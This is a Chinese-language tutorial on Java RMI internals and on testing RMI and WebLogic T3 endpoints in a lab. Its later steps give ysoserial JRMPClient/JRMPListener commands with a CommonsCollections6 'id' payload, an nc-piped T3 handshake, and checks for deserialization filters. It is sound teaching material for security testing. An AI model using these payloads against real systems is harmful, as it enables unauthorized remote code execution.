RMI
========================================

本节导学
----------------------------------------
学完这一节，你能说清一次远程方法调用在字节层面发生了什么，能自己起一个 Registry 让客户端调到你的对象，并能判断目标上的 RMI 端口是"只能探测"还是"能进反序列化"。
前置知识：类加载与序列化（见 ``language/java/class`` 与 ``language/java/unserialize``）、TCP 与抓包的基本操作。
工作中它出现在：内网扫描发现 1099 端口、WebLogic 的 T3 入口、以及任何把 ``LocateRegistry`` 暴露到外网的 Java 应用。

原理
----------------------------------------
RMI（Remote Method Invocation，远程方法调用）让客户端 JVM 里的对象像调用本地对象一样，调用服务端 JVM 里对象的方法。类比点外卖：你对着菜单（接口）说"来一份 age"，店员（Stub）把你的话写成订单（序列化流）传回厨房（Skeleton），厨房做完把结果打包送回来。你不需要知道厨房在哪、怎么做的。

两个核心概念是 Stub 与 Skeleton，它们实现同一套接口。Stub 在客户端，不做真正实现，只负责打包参数、发请求、解包返回值；Skeleton 在服务端，监听连接、解包、找到真正的方法并调用。

因果链：方法名与参数必须跨进程传输 → 只能走序列化 → 服务端用 ``ObjectInputStream`` 读回来 → ``readObject`` 被自动调用 → 只要 classpath 里有可用 gadget，读流这个动作本身就等于执行代码。RMI 的每个入口（Registry、DGC、远程对象）都建立在这条链上。

调用步骤
----------------------------------------
- 客户端调用 Stub 上的方法
- Stub 打包调用信息（方法名、参数），通过网络发给 Skeleton
- Skeleton 解包，找出真正被调用的方法与所在对象
- 调用真正服务对象上的方法，把结果交给 Skeleton
- Skeleton 把结果打包发回 Stub
- Stub 解包，把返回值交给调用者

协议层
----------------------------------------
JRMP（Java Remote Method Protocol）是 RMI 之下、TCP 之上的线路层协议，只适用于 Java 之间，要求两端都有 Java 对象。它的握手很好认：前 4 字节是 ``4a 52 4d 49``，即 ASCII 的 ``JRMI``；随后 2 字节是版本号；再一个字节是协议类型，``4b`` 表示 SingleOpProtocol（一问一答），``4c`` 表示 StreamProtocol（长连接多路复用）。握手之后的数据就是标准序列化流，以 ``ac ed 00 05`` 开头。

T3 是 WebLogic 对 RMI 规范的实现，用于 WebLogic 与其他 Java 程序之间传输信息，可以理解为"把 JNDI 能力暴露给外部调用的接口"。它的握手以 ASCII 的 ``t3`` 开头，后面跟版本串。

最小样例
----------------------------------------
接口定义（必须继承 ``Remote``，方法抛 ``RemoteException``）：
::

    public interface Person extends java.rmi.Remote {
        int getAge() throws java.rmi.RemoteException;
        String getName() throws java.rmi.RemoteException;
    }

服务端实现与导出：
::

    public class PersonServer extends java.rmi.server.UnicastRemoteObject implements Person {
        private final int age; private final String name;
        public PersonServer(String name, int age) throws java.rmi.RemoteException {
            this.age = age; this.name = name;
        }
        public int getAge() { return age; }
        public String getName() { return name; }
    }

Stub 侧的关键几行，说明"Stub 到底发了什么"：
::

    ObjectOutputStream out = new ObjectOutputStream(socket.getOutputStream());
    out.writeObject("age");   // 方法名当字符串发过去
    out.flush();
    return new ObjectInputStream(socket.getInputStream()).readInt();

分类与判断
----------------------------------------
按接入点分，判据是端口与响应特征。
- Registry：默认 1099，``Naming.list`` 可枚举已绑定名字，是首选探测点
- 远程对象直连端口：导出时指定的随机端口，需从 Registry 的响应里取回
- DGC 与 Activation（rmid）：前者是分布式垃圾回收，同样是序列化入口，常被当作 gadget 投递点；后者是老环境才有的激活服务

按载荷分，判据是目标 JDK 与 classpath。
- 远程类加载：借助 codebase 让目标下载你的类，受 ``useCodebaseOnly`` 与版本限制
- 本地 gadget：不下载类，只发序列化对象，靠目标已有依赖完成执行
- 仅探测：只看端口是否开放、是否回 JRMP 握手，不追求执行

按实现分，判据是握手字节。
- 标准 JRMP：``4a 52 4d 49``；WebLogic T3：``t3`` 加版本串；Spring RMI 与 HTTP Invoker 走 HTTP，但 body 仍是序列化流

前置知识速查
----------------------------------------
- 导出对象：``UnicastRemoteObject.exportObject(obj, PORT)`` 或直接继承
- 起注册表：``LocateRegistry.createRegistry(PORT)``，或命令行 ``rmiregistry PORT``
- 绑定名字：``Naming.bind("rmi://TARGET:PORT/Person", obj)``
- 客户端查找：``(Person) Naming.lookup("rmi://TARGET:PORT/Person")``
- 序列化流头 ``ac ed 00 05``；默认端口 1099，导出对象另开一个随机端口

环境准备
----------------------------------------
- 三个 JDK 对照：8u102（允许远程加载）、8u191（关掉 LDAP 信任）、17（只剩本地 gadget）
- 攻击与观测：ysoserial 生成载荷、marshalsec 起引用服务；``tcpdump -i any -n port 1099`` 或 Wireshark 看前 16 字节
- 靶场：vulhub 的 WebLogic 或一个自己写的 RMI demo，地址统一写 TARGET:PORT

第一步：起服务，让 Registry 有东西可查
----------------------------------------
::

    # 1) 编译并起服务端
    javac *.java -d classes && java -cp classes PersonServer

    # 2) 另开一个窗口列出已绑定的名字（内部调用 Naming.list）
    java -cp classes ListDemo

    # 3) 客户端调用
    java -cp classes PersonClient

应看到：``Naming.list`` 返回包含 ``Person`` 的数组，客户端打印 ``name is age years old``。若 list 报 ``Connection refused``，是注册表没起；若 lookup 报 ``NotBoundException``，是名字拼错或绑定发生在别的注册表上。

第二步：抓包确认这是 JRMP
----------------------------------------
::

    tcpdump -i any -n -X port 1099

    # 只看握手的前 16 字节
    tshark -r rmi.pcap -Y "tcp.payload" -T fields -e tcp.payload | head

应看到：服务端回包以 ``4a52 4d49`` 开头，紧接着是版本与协议字节，再往后出现 ``aced 0005``。这三段齐了，才能确定"这条连接吃 Java 序列化"，后面的 gadget 思路才成立。

第三步：把"读流"变成执行
----------------------------------------
::

    # 用 ysoserial 生成一个只做 DNS 回连的载荷，先验证链路
    java -jar ysoserial.jar JRMPClient "TARGET_IP:PORT" > payload.bin

    # 起一个本地监听，模拟被攻击的注册表
    java -cp ysoserial.jar ysoserial.exploit.JRMPListener PORT CommonsCollections6 "id"

应看到：监听端收到 JRMI 握手，随后抛出与 gadget 相关的异常或直接执行命令。判读要点是"监听端有没有解出对象"，而不是客户端有没有报错。

第四步：T3 入口的指纹
----------------------------------------
::

    # WebLogic T3 握手，直接手写协议头
    printf 't3 9.2.3.0\nAS:255\nHL:19\nMS:10000000\nPU:t3://TARGET:PORT\n\n' | nc TARGET PORT

应看到：返回一段以 ``HELO:`` 开头的文本，后面跟版本信息。有 ``HELO`` 说明 T3 开着，可以继续谈序列化；返回 404 或直接断开，说明这条路不通。

第五步：确认版本闸门
----------------------------------------
::

    java -version
    jcmd PID VM.flags | tr ' ' '\n' | grep -Ei 'codebase|serialFilter'

应看到：低版本无 ``useCodebaseOnly`` 之外的额外限制；8u121 之后带 JEP 290，序列化过滤器可能已在生效。判断结论写成"远程加载可用/不可用 + 是否启用过滤器"，不要只写版本号。

验证与判读
----------------------------------------
- 成功证据分三级：端口回握手、Registry 能 list、监听端解出对象并执行，越往后越硬
- 只有握手说明服务是 RMI、还没验证序列化入口；有 list 无对象则 gadget 不匹配，换 chain 或换入口
- 失败时先查三件事：端口是否被防火墙挡、目标 classpath 有没有对应依赖、JDK 是否启用了过滤器

常见坑
----------------------------------------
- 现象：客户端卡住不返回。原因：导出对象用了随机端口，防火墙上没放行。
- 现象：lookup 报 ClassCastException。原因：两端接口不是同一个类加载器加载的。
- 现象：本地成功、目标失败。原因：目标 JDK 版本更高，过滤器或信任开关把路堵了。
- 现象：T3 握手有 HELO 但发载荷就断。原因：WebLogic 对协议头字段校验更严，需按版本调整。

练习
----------------------------------------
1. 起一个 Registry 并绑定两个对象，用 ``Naming.list`` 枚举出来
2. 抓一次完整的 JRMP 会话，标出握手、方法名、返回值三段
3. 用 8u102 与 8u191 各跑一次远程类加载，记录差异并解释原因
4. 把载荷换成只发 DNS 查询的版本，说明它能证明什么、不能证明什么；再设计一条目标为 8u191、只开 T3 时走本地 gadget 的路径

小结
----------------------------------------
原理：RMI 把方法名与参数序列化后传输，服务端读流就会触发 ``readObject``。
判据：端口回 ``JRMI`` 握手、Registry 可枚举、目标 classpath 有可用 chain，三条齐了才成立。
动作：先握手探路，再 list 确认，最后按版本决定走远程加载还是本地 gadget。

参考链接
----------------------------------------
- `Java RMI 教程 <https://docs.oracle.com/javase/tutorial/rmi/>`_
- `Java RMI Release Notes <https://docs.oracle.com/javase/7/docs/technotes/guides/rmi/relnotes.html>`_
- `Far Sides of Java Remote Protocols (BlackHat EU 2019) <https://i.blackhat.com/eu-19/Wednesday/eu-19-An-Far-Sides-Of-Java-Remote-Protocols.pdf>`_
- `marshalsec <https://github.com/mbechler/marshalsec>`_
